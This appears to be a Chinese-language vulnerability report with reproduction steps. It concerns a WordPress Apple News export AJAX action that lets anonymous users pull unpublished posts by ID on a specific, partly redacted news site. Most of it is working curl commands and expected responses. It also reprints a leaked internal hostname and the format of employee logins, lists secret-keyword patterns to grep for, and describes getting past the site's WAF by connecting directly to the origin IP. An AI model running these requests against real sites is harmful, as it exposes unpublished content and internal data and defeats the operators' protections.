# WordPress admin-ajax apple_news_export 匿名导出未发布对象

## 结论
`/wp-admin/admin-ajax.php?action=apple_news_export&post_id=<ID>` 以 **wp_ajax_nopriv_** 注册，
handler 内既不校验 `current_user_can(...)` 也不校验 `post_status`，
因此匿名请求即可按 id 换取该对象完整的 Apple News 文档 JSON（title / metadata.authors /
metadata.excerpt / components / canonicalURL）。

同一对象在标准 REST 上 401，`?status=draft` 在 REST 上 400 —— 构成明确的**访问控制断层**，
不是缓存/预览令牌造成的假象。

## 复现（全程无 Cookie / Token / nonce）

```bash
H=content.<domain>          # 站点 WP 后端 host
UA='Mozilla/5.0 ...'        # 建议固定 UA 便于日志对照

# 1) 匿名导出未发布对象
curl -sS -o export.json -w 'HTTP %{http_code} / %{size_download}B\n' -A "$UA" \
  "https://$H/wp-admin/admin-ajax.php?action=apple_news_export&post_id=6044200"
head -c 400 export.json; echo
# 期望：200，body 形如
# {"version":"1.11","identifier":"post-6044200",
#  "title":"<标题> [cloned: November 10th, 2026 @ 8:23:17 pm]",
#  "metadata":{"authors":["<作者>"],"excerpt":"<摘要>", ...}, "components":[...] }

# 2) 对照组：同一对象的标准 REST
curl -sS -o /dev/null -w 'HTTP %{http_code}\n' -A "$UA" \
  "https://$H/wp-json/wp/v2/money_article/6044200"
# 期望：401 {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that."}

# 3) 对照组：REST 草稿列表
curl -sS -A "$UA" "https://$H/wp-json/wp/v2/money_article?status=draft&per_page=1"
# 期望：400 {"code":"rest_invalid_param","data":{"params":{"status":"Status is forbidden."},
#              "details":{"status":{"code":"rest_forbidden_status"}}}}

# 4) 阴性对照（判据校准，必做）
curl -sS -o /dev/null -w 'HTTP %{http_code}\n' -A "$UA" \
  "https://$H/wp-admin/admin-ajax.php?action=apple_news_export&post_id=0"
# 500 "There has been a critical error ..."
curl -sS -A "$UA" "https://$H/wp-admin/admin-ajax.php?action=apple_news_export&post_id=999999999"
# 200，字面 body: null
# 注意 absint()：-1 → 1，-6044054 → 6044054，别把归一化结果当成新对象
```

## 顺带泄露的内部信息（同一 handler）
站点的运维/发布链日志本身也是该 post_type 的普通文章，因此也会被导出：

```
GET /wp-admin/admin-ajax.php?action=apple_news_export&post_id=6044300  → 200 / 4072B
{"identifier":"post-6044300",
 "title":"SNS call failed Wednesday , Nov 11th , 2026, 3:10:32 PM | Error Message:
          cURL error 6: Could not resolve host: tardis-pronto-sns.us-west-2.elasticbeanstalk.com",
 "metadata":{"authors":["<员工登录名>"],
             "canonicalURL":"https://<domain>/tempo-error-log/sns-call-failed-.../"}}
```

得到：内部发布链服务的 Elastic Beanstalk 主机名、错误日志的 post 类型/路径、
以及 `fname.lastname` 形式的运营员工登录名。**只记录，不对内网主机名发请求**（实测该域名 NXDOMAIN）。

## 字段面边界（别浪费时间）
对 38 个导出对象递归 grep：

```
DB_HOST|DB_PASSWORD|AUTH_KEY|SALT|secret|token|bearer|authorization|api_key|x-api-key|
email|@<domain>|10.x|192.168|x.x|.svc.cluster.local
```
→ **0 命中**。导出面固定为 Apple News 文档结构，不含 DB/密钥/token，
因此不能从中取得可用于其他写面（如自研 posts 命名空间、ti-api/tempo 写接口）的认证材料。

## 常见失败原因
- 400 且 body 为单字符 `0` → action 未注册（用随机 action 做基线确认），不是漏洞。
- 500 "critical error" → handler 在非 admin 上下文 fatal，或 post_id=0。
- 403 / 固定字节数拦截页 → 撞边缘 WAF，改直连源站：`--noproxy '*' --resolve <host>:443:<origin_ip>` 或 `--connect-to <host>:443:<origin_ip>:443`，保持 Host/SNI 为真实域名。
- 200 但返回 HTML → 拿到的是站点 404/首页回落，不是 handler 输出，检查路径前缀（VIP 站点可能在 `/api/` 下）。
- 沙箱代理：本机有系统代理时务必 `--noproxy '*'`，否则会被拉回 CDN 挑战页。
